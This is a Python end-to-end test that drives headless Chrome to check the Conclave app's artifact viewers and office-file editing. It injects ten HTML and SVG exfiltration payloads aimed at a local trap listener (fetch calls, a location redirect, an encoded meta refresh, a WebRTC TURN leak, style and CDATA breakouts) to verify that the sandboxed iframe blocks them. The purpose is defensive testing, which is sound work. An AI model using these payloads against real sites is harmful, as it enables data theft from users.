from __future__ import annotations

import http.server
import json
import os
import shutil
import socket
import subprocess
import tempfile
import threading
import time
import uuid

import httpx
import pytest

from e2e.browser.chrome import _CDP, _find_chrome, _free_port
from e2e.browser.helpers import EDGE
from e2e.browser.sample_files import _make_docx, _make_pdf, _make_pptx, _make_xlsx

SESSION = os.environ.get("CONCLAVE_E2E_SESSION", "http://localhost:8101")


SVC_TOKEN = os.environ.get("CONCLAVE_SERVICE_TOKEN", "dev-service-token")


def test_browser_artifact_viewers_and_csp_exfil_defense():
    chrome = _find_chrome()
    if not chrome:
        pytest.skip("no headless Chrome/Chromium binary found on this host")
    try:
        httpx.get(f"{EDGE}/healthz", timeout=3).raise_for_status()
    except (httpx.HTTPError, OSError):
        pytest.skip("live Conclave stack is not running on http://localhost:8080")

    for entry_path in ("/", "/index.html", "/INDEX.HTML"):
        idx_resp = httpx.get(f"{EDGE}{entry_path}", timeout=5)
        assert idx_resp.status_code == 200, entry_path
        assert "frame-src blob:" in idx_resp.headers.get("content-security-policy", ""), entry_path
    assert httpx.get(f"{EDGE}/index.html%00", timeout=5).status_code in (400, 404)
    assert httpx.get(f"{EDGE}/nonexistent-worker-9999.js", timeout=5).status_code == 404
    for worker in ("docx-import-worker.js", "native-parser-worker.js", "xlsx-worker.js"):
        wr = httpx.get(f"{EDGE}/{worker}", timeout=5)
        assert wr.status_code == 200 and "javascript" in wr.headers.get("content-type", "").lower(), worker

    exfil_hits: list[str] = []

    class _TcpLoggingHttpServer(http.server.HTTPServer):
        def get_request(self):
            conn, addr = super().get_request()
            exfil_hits.append(f"TCP:{addr[0]}:{addr[1]}")
            return conn, addr

    class _Trap(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            exfil_hits.append(f"HTTP:{self.path}")
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"ok")

        def log_message(self, *_):
            pass

    trap_port = _free_port()
    trap_srv = _TcpLoggingHttpServer(("127.0.0.1", trap_port), _Trap)
    trap_thread = threading.Thread(target=trap_srv.serve_forever, daemon=True)
    trap_thread.start()

    udp_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    udp_sock.bind(("127.0.0.1", 0))
    udp_port = udp_sock.getsockname()[1]
    udp_sock.settimeout(0.2)
    stop_traps = threading.Event()

    def _udp_watch():
        while not stop_traps.is_set():
            try:
                data, _addr = udp_sock.recvfrom(4096)
                if data:
                    exfil_hits.append(f"UDP:{data[:80]!r}")
            except TimeoutError:
                continue
            except OSError:
                break

    udp_thread = threading.Thread(target=_udp_watch, daemon=True)
    udp_thread.start()

    ana = httpx.Client(base_url=EDGE, headers={"X-Conclave-User": "ana"}, timeout=30)
    core = httpx.Client(
        base_url=SESSION,
        headers={"Authorization": f"Bearer {SVC_TOKEN}", "X-Conclave-Service": "agents"},
        timeout=30,
    )
    room_name = f"Browser Smoke {uuid.uuid4().hex[:6]}"
    sp = ana.post("/api/spaces", json={"name": room_name, "members": ["ben"]}).json()["space_id"]
    task_id = core.post(
        "/v1/tasks", json={"space_id": sp, "requested_by": "ana", "agent_role": "lead"}
    ).json()["task_id"]

    trap = f"http://127.0.0.1:{trap_port}"
    artifacts_to_check: list[tuple[str, str]] = []

    def _create_inline(mode: str, title: str, content: str):
        r = core.post(
            f"/v1/tasks/{task_id}/artifacts",
            json={"render_mode": mode, "title": title, "content": content},
        )
        assert r.status_code == 201, r.text
        artifacts_to_check.append((mode, title))

    _create_inline(
        "chart",
        "Smoke Chart",
        json.dumps(
            {
                "type": "waterfall",
                "title": "Smoke Chart",
                "xKey": "stage",
                "series": [{"key": "val", "label": "Leverage"}],
                "data": [{"stage": "Open", "val": 3.5}, {"stage": "Close", "val": 4.2, "isTotal": True}],
            }
        ),
    )
    _create_inline("mermaid", "Smoke Mermaid", "flowchart LR\n  A[Start] --> B[Verify] --> C[Done]")
    _create_inline("html", "Smoke HTML Clean", "<h1>Hello Sandboxed HTML</h1><p>Rendered safely.</p>")
    _create_inline(
        "svg",
        "Smoke SVG Clean",
        '<svg xmlns="http://www.w3.org/2000/svg" width="120" height="40"><rect width="120" height="40" fill="#2563eb"/><text x="10" y="25" fill="#fff">SVG OK</text></svg>',
    )
    _create_inline(
        "html", "Exfil 1 Fetch", f"<img src='{trap}/img1'><script>fetch('{trap}/fetch1')</script><p>e1</p>"
    )
    _create_inline(
        "html",
        "Exfil 2 CommentHead",
        f"<!--<head>--><script>fetch('{trap}/c2')</script><head></head><p>e2</p>",
    )
    _create_inline("html", "Exfil 3 PreHead", f"<script>fetch('{trap}/p3')</script><head></head><p>e3</p>")
    _create_inline("html", "Exfil 4 HeadX", f"<head-x><script>fetch('{trap}/hx4')</script></head-x><p>e4</p>")
    _create_inline(
        "html", "Exfil 5 Location", f"<script>window.location='{trap}/loc5?d=SECRET'</script><p>e5</p>"
    )
    _create_inline(
        "html", "Exfil 6 MetaRefresh", f'<meta http-equiv="&#114;efresh" content="0;url={trap}/m6"><p>e6</p>'
    )
    _create_inline(
        "svg",
        "Exfil 7 SvgScript",
        f'<svg xmlns="http://www.w3.org/2000/svg" onload="fetch(\'{trap}/s7\')"><script>fetch(\'{trap}/s7b\')</script><link rel="preconnect" href="{trap}"/><image href="{trap}/s7i"/></svg>',
    )
    _create_inline(
        "html",
        "Exfil 8 WebRTC+Preconnect",
        f'<link rel="preconnect" href="{trap}"><link rel="dns-prefetch" href="//leak.invalid">'
        f"<script>var pc=new RTCPeerConnection({{iceServers:[{{urls:'turn:127.0.0.1:{udp_port}',username:'FALCON-SECRET',credential:'x'}}]}});pc.createDataChannel('x');pc.createOffer().then(o=>pc.setLocalDescription(o));</script><p>e8</p>",
    )
    _create_inline(
        "html",
        "Exfil 9 StyleBreakout",
        f'<style><@import x;/style><link rel=prerender href="{trap}/style9?d=SECRET"></style><p>e9</p>',
    )
    _create_inline(
        "svg",
        "Exfil 10 SvgCdataStyle",
        f'<svg xmlns="http://www.w3.org/2000/svg"><style><![CDATA[</style><link rel=prerender href="{trap}/svg10?d=SECRET">]]></style><rect width="10" height="10"/></svg>',
    )

    for fname, raw, ctype, mode in [
        (
            "Smoke_Doc.docx",
            _make_docx(["Northwind Credit Memo", "Leverage 4.1x"]),
            "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
            "docx",
        ),
        (
            "Smoke_Model.xlsx",
            _make_xlsx(),
            "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
            "xlsx",
        ),
        (
            "Smoke_Deck.pptx",
            _make_pptx(),
            "application/vnd.openxmlformats-officedocument.presentationml.presentation",
            "pptx",
        ),
        ("Smoke_Sheet.pdf", _make_pdf(), "application/pdf", "pdf"),
        ("Smoke_Comps.csv", b"Issuer,Leverage\nNorthwind,4.1x\n", "text/csv", "csv"),
    ]:
        up = ana.post(
            f"/api/spaces/{sp}/files", files={"file": (fname, raw, ctype)}, data={"post_message": "false"}
        )
        assert up.status_code == 201, up.text
        artifacts_to_check.append((mode, fname))

    cdp_port = _free_port()
    user_dir = tempfile.mkdtemp(prefix="conclave-chrome-")
    proc = subprocess.Popen(
        [
            chrome,
            "--headless=new",
            "--disable-gpu",
            "--no-sandbox",
            f"--remote-debugging-port={cdp_port}",
            f"--user-data-dir={user_dir}",
            "about:blank",
        ],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    try:
        ws_url = None
        for _ in range(50):
            try:
                tabs = httpx.get(f"http://127.0.0.1:{cdp_port}/json/list", timeout=1).json()
                page_tab = next(
                    (t for t in tabs if t.get("type") == "page" and t.get("webSocketDebuggerUrl")), None
                )
                if page_tab:
                    ws_url = page_tab["webSocketDebuggerUrl"]
                    break
            except (httpx.HTTPError, OSError, ValueError):
                time.sleep(0.1)
                continue
            time.sleep(0.1)
        assert ws_url, "Chrome CDP did not become ready"

        with _CDP(ws_url) as cdp:
            cdp.call(
                "Emulation.setDeviceMetricsOverride",
                {"width": 1440, "height": 900, "deviceScaleFactor": 1, "mobile": False},
            )
            cdp.call("Page.navigate", {"url": f"{EDGE}/index.html"})
            time.sleep(1.0)
            cdp.eval("localStorage.setItem('conclave.user', 'ana'); location.reload();")
            found = False
            for _ in range(40):
                found = bool(
                    cdp.eval(
                        f"(() => {{ const btn = [...document.querySelectorAll('nav button')].find(b => b.textContent.includes({json.dumps(room_name)})); if (btn) {{ btn.click(); return true; }} return false; }})()"
                    )
                )
                if found:
                    break
                time.sleep(0.25)
            assert found, f"could not find room '{room_name}' in sidebar"
            for _ in range(30):
                cnt = cdp.eval(
                    "document.querySelectorAll('[data-testid=\"conclave-aside\"] .art-mini-tag').length"
                )
                if cnt and cnt >= len(artifacts_to_check):
                    break
                time.sleep(0.25)

            cdp.failed_urls.clear()

            check_sequence = [*artifacts_to_check, ("docx", "Smoke_Doc.docx")]
            width_checked = False
            for mode, label in check_sequence:
                clicked = cdp.eval(
                    f"(() => {{ const b = [...document.querySelectorAll('[data-testid=\"conclave-aside\"] button.link-btn')].find(x => x.textContent.includes({json.dumps(label)})); if (b) {{ b.click(); return true; }} return false; }})()"
                )
                assert clicked, f"could not click artifact {label} ({mode}) in sidebar"
                for _ in range(30):
                    if cdp.eval(
                        'Boolean(document.querySelector(\'aside.artifact-drawer button[aria-label="Expand split pane"], aside.artifact-drawer button[aria-label="Compact width"]\'))'
                    ):
                        break
                    time.sleep(0.1)
                wait_s = 3.0 if mode in ("docx", "xlsx", "pptx") else 0.7
                time.sleep(wait_s)
                state = cdp.eval(
                    """(() => {
                      const drawer = document.querySelector('aside.artifact-drawer');
                      if (!drawer) return { open: false };
                      const rect = drawer.getBoundingClientRect();
                      const txt = drawer.innerText || '';
                      const iframe = drawer.querySelector('iframe.sandbox-iframe');
                      const pdfPage = drawer.querySelector('.pdf-page canvas');
                      const svg = drawer.querySelector('[data-testid="conclave-chart"] svg, [data-testid="conclave-mermaid"] svg');
                      const tbl = drawer.querySelector('table.md-table');
                      const officeCanvas = drawer.querySelector('.office-canvas');
                      const officeHtmlLen = officeCanvas ? officeCanvas.innerHTML.length : 0;
                      return {
                        open: true,
                        width: rect.width,
                        txt: txt.slice(0, 600),
                        hasIframe: Boolean(iframe),
                        sandboxAttr: iframe ? iframe.getAttribute('sandbox') : null,
                        hasPdf: Boolean(pdfPage && pdfPage.width > 100),
                        hasSvg: Boolean(svg),
                        hasTable: Boolean(tbl),
                        officeHtmlLen,
                      };
                    })()"""
                )
                assert state and state.get("open"), f"drawer did not open for {label}"
                txt = state["txt"]
                assert "NG0910" not in txt, f"NG0910 error on {label}"
                assert "Could not initialize" not in txt, f"init failure on {label}: {txt}"
                assert "setWasmSource" not in txt, f"HIGH 3 DOCX reopen error on {label}: {txt}"
                assert "import worker failed" not in txt.lower(), f"DOCX worker failure on {label}: {txt}"
                assert "couldn't open this deck" not in txt.lower(), f"PPTX worker failure on {label}: {txt}"
                if not width_checked:
                    assert state["width"] >= 520, f"M8 drawer stuck narrow: {state['width']}"
                    cdp.eval(
                        "document.querySelector('aside.artifact-drawer button[aria-label=\"Expand split pane\"]')?.click()"
                    )
                    time.sleep(0.2)
                    exp_w = cdp.eval(
                        "document.querySelector('aside.artifact-drawer')?.getBoundingClientRect().width || 0"
                    )
                    assert exp_w >= 750, f"M8 expand did not widen drawer: {exp_w}"
                    cdp.eval(
                        "document.querySelector('aside.artifact-drawer button[aria-label=\"Compact width\"]')?.click()"
                    )
                    time.sleep(0.1)
                    width_checked = True
                if mode in ("chart", "mermaid"):
                    assert state["hasSvg"], f"expected rendered SVG for {label}"
                elif mode in ("html", "svg"):
                    assert state["hasIframe"] and state["sandboxAttr"] in ("", "allow-scripts"), state
                elif mode == "pdf":
                    assert state["hasPdf"], f"expected blob: PDF iframe for {label}"
                elif mode == "csv":
                    assert state["hasTable"], f"expected sortable CSV table for {label}"
                elif mode in ("docx", "xlsx", "pptx"):
                    assert state["officeHtmlLen"] > 40, (
                        f"expected rendered Extend-HQ {mode} DOM for {label}: {state}"
                    )
                    if mode == "docx":
                        cdp.eval(
                            "(() => { const b = [...document.querySelectorAll('aside.artifact-drawer button')].find(x => x.textContent.includes('Enable live editing')); b?.click(); })()"
                        )
                        time.sleep(0.35)
                        after_edit_txt = cdp.eval(
                            "document.querySelector('aside.artifact-drawer')?.innerText || ''"
                        )
                        assert "Unsaved edits" not in after_edit_txt, (
                            f"M7 false dirty state on DOCX: {after_edit_txt}"
                        )
                        focused = cdp.eval(
                            """(() => {
                              const root = document.querySelector('aside.artifact-drawer .office-canvas');
                              if (!root) return { err: 'no .office-canvas' };
                              const findTarget = (container) => {
                                const tw = document.createTreeWalker(container, NodeFilter.SHOW_TEXT);
                                let node;
                                while ((node = tw.nextNode())) {
                                  if (node.textContent && node.textContent.includes('Northwind')) {
                                    const rng = document.createRange();
                                    rng.selectNodeContents(node);
                                    const r = rng.getBoundingClientRect();
                                    if (r.width > 0 && r.height > 0) return { x: Math.round(r.left + 8), y: Math.round(r.top + r.height / 2) };
                                  }
                                }
                                for (const el of container.querySelectorAll('*')) {
                                  if (el.shadowRoot) {
                                    const hit = findTarget(el.shadowRoot);
                                    if (hit) return hit;
                                  }
                                }
                                return null;
                              };
                              const hit = findTarget(root);
                              if (hit) return hit;
                              const r = root.getBoundingClientRect();
                              return { x: Math.round(r.left + r.width / 2), y: Math.round(r.top + 140), fallback: root.innerHTML.slice(0, 300) };
                            })()"""
                        )
                        assert isinstance(focused, dict) and "x" in focused, (
                            f"expected editable DOCX surface inside .office-canvas: {focused}"
                        )
                        cdp.call(
                            "Input.dispatchMouseEvent",
                            {
                                "type": "mousePressed",
                                "x": focused["x"],
                                "y": focused["y"],
                                "button": "left",
                                "clickCount": 1,
                            },
                        )
                        cdp.call(
                            "Input.dispatchMouseEvent",
                            {
                                "type": "mouseReleased",
                                "x": focused["x"],
                                "y": focused["y"],
                                "button": "left",
                                "clickCount": 1,
                            },
                        )
                        time.sleep(0.2)
                        cdp.call(
                            "Input.dispatchKeyEvent",
                            {"type": "keyDown", "key": "a", "code": "KeyA", "text": "a"},
                        )
                        cdp.call("Input.dispatchKeyEvent", {"type": "keyUp", "key": "a", "code": "KeyA"})
                        time.sleep(0.45)
                        typed_txt = cdp.eval(
                            "document.querySelector('aside.artifact-drawer')?.innerText || ''"
                        )
                        assert "Unsaved edits" in typed_txt, (
                            f"HIGH-2: real DOCX typing did not mark dirty (click={focused}): {typed_txt}"
                        )
                    elif mode == "xlsx":
                        cdp.eval(
                            "(() => { const b = [...document.querySelectorAll('aside.artifact-drawer button')].find(x => x.textContent.includes('Enable live editing')); b?.click(); })()"
                        )
                        time.sleep(2.0)
                        assert "Unsaved edits" not in (
                            cdp.eval("document.querySelector('aside.artifact-drawer')?.innerText || ''")
                        ), "XLSX false dirty on enable"
                        cell_pt = cdp.eval(
                            """(() => {
                              const box = document.querySelector('aside.artifact-drawer .office-canvas');
                              if (!box) return null;
                              const r = box.getBoundingClientRect();
                              return {
                                x: Math.round(r.left + 150),
                                y: Math.round(Math.max(r.top, 200) + 200),
                                rect: { top: Math.round(r.top), h: Math.round(r.height), w: Math.round(r.width) },
                              };
                            })()"""
                        )
                        assert isinstance(cell_pt, dict), (
                            f"expected XLSX canvas inside .office-canvas: {cell_pt}"
                        )
                        cdp.call(
                            "Input.dispatchMouseEvent",
                            {
                                "type": "mousePressed",
                                "x": cell_pt["x"],
                                "y": cell_pt["y"],
                                "button": "left",
                                "clickCount": 1,
                            },
                        )
                        cdp.call(
                            "Input.dispatchMouseEvent",
                            {
                                "type": "mouseReleased",
                                "x": cell_pt["x"],
                                "y": cell_pt["y"],
                                "button": "left",
                                "clickCount": 1,
                            },
                        )
                        time.sleep(0.1)
                        cdp.call(
                            "Input.dispatchMouseEvent",
                            {
                                "type": "mousePressed",
                                "x": cell_pt["x"],
                                "y": cell_pt["y"],
                                "button": "left",
                                "clickCount": 2,
                            },
                        )
                        cdp.call(
                            "Input.dispatchMouseEvent",
                            {
                                "type": "mouseReleased",
                                "x": cell_pt["x"],
                                "y": cell_pt["y"],
                                "button": "left",
                                "clickCount": 2,
                            },
                        )
                        time.sleep(0.25)
                        cdp.call("Input.insertText", {"text": "777"})
                        time.sleep(0.1)
                        cdp.call(
                            "Input.dispatchKeyEvent",
                            {"type": "keyDown", "key": "Enter", "code": "Enter", "windowsVirtualKeyCode": 13},
                        )
                        cdp.call(
                            "Input.dispatchKeyEvent",
                            {"type": "keyUp", "key": "Enter", "code": "Enter", "windowsVirtualKeyCode": 13},
                        )
                        time.sleep(0.6)
                        xl_dirty = cdp.eval(
                            "document.querySelector('aside.artifact-drawer')?.innerText || ''"
                        )
                        assert "Unsaved edits" in xl_dirty, (
                            f"XLSX cell edit did not mark dirty (pt={cell_pt}): {xl_dirty}"
                        )
                        cdp.eval(
                            "(() => { const b = [...document.querySelectorAll('aside.artifact-drawer button')].find(x => x.textContent.includes('Editing enabled')); b?.click(); })()"
                        )
                        time.sleep(0.3)
                        assert cdp.eval(
                            "Boolean(document.querySelector('[data-testid=\"conclave-confirm\"]'))"
                        ), "Blocker 3: turning off XLSX editing did not ask!"
                        cdp.eval(
                            "[...document.querySelectorAll('[data-testid=\"conclave-confirm\"] button')].find(b => b.textContent === 'Keep editing')?.click()"
                        )
                        time.sleep(0.15)
                        assert "Unsaved edits" in (
                            cdp.eval("document.querySelector('aside.artifact-drawer')?.innerText || ''")
                        ), "Blocker 3: Cancel lost XLSX edits!"
                        cdp.eval(
                            "(() => { const b = [...document.querySelectorAll('aside.artifact-drawer button')].find(x => x.textContent.includes('Save as v2')); b?.click(); })()"
                        )
                        saved_v2 = False
                        for _ in range(30):
                            t_now = cdp.eval(
                                "document.querySelector('aside.artifact-drawer')?.innerText || ''"
                            )
                            assert "Could not save new version" not in t_now, (
                                f"Blocker 1: XLSX save failed: {t_now}"
                            )
                            if "v2" in t_now and "Unsaved edits" not in t_now:
                                saved_v2 = True
                                break
                            time.sleep(0.25)
                        assert saved_v2, "Blocker 1: XLSX did not advance cleanly to v2!"
                        arts_now = ana.get(f"/api/spaces/{sp}/artifacts").json()
                        xl_v2 = next(
                            (
                                a
                                for a in arts_now
                                if a["name"] == "Smoke_Model.xlsx" and a.get("version") == 2
                            ),
                            None,
                        )
                        assert xl_v2 is not None, f"expected v2 of Smoke_Model.xlsx in artifacts: {arts_now}"
                        xl_v2_det = ana.get(f"/api/spaces/{sp}/artifacts/{xl_v2['artifact_id']}").json()
                        assert any("777" in c["text"] for c in xl_v2_det["chunks"]), (
                            f"Blocker 1: saved XLSX v2 lost edit 777! chunks={xl_v2_det['chunks']}"
                        )
                cdp.eval(
                    "document.querySelector('aside.artifact-drawer button[aria-label=\"Close artifact drawer\"]')?.click()"
                )
                time.sleep(0.15)
                if mode == "docx":
                    assert cdp.eval(
                        "Boolean(document.querySelector('[data-testid=\"conclave-confirm\"]'))"
                    ), "HIGH-2/M7: closing dirty DOCX did not ask!"
                    cdp.eval(
                        "[...document.querySelectorAll('[data-testid=\"conclave-confirm\"] button')].find(b => b.textContent === 'Discard')?.click()"
                    )
                    time.sleep(0.15)

            time.sleep(1.0)
            ng_errors = [e for e in cdp.console_errors + cdp.exceptions if "NG0910" in e]
            assert not ng_errors, f"Angular NG0910 console errors: {ng_errors}"
            worker_404s = [(st, u) for st, u in cdp.failed_urls if st == 404 and u.startswith(EDGE)]
            assert not worker_404s, f"M9 unexpected 404 asset/worker loads: {worker_404s}"
    finally:
        stop_traps.set()
        udp_sock.close()
        proc.terminate()
        try:
            proc.wait(timeout=5)
        except subprocess.TimeoutExpired:
            proc.kill()
        trap_srv.shutdown()
        shutil.rmtree(user_dir, ignore_errors=True)

    assert exfil_hits == [], f"H2 FAILURE: sandboxed iframe reached exfil listener with: {exfil_hits}"
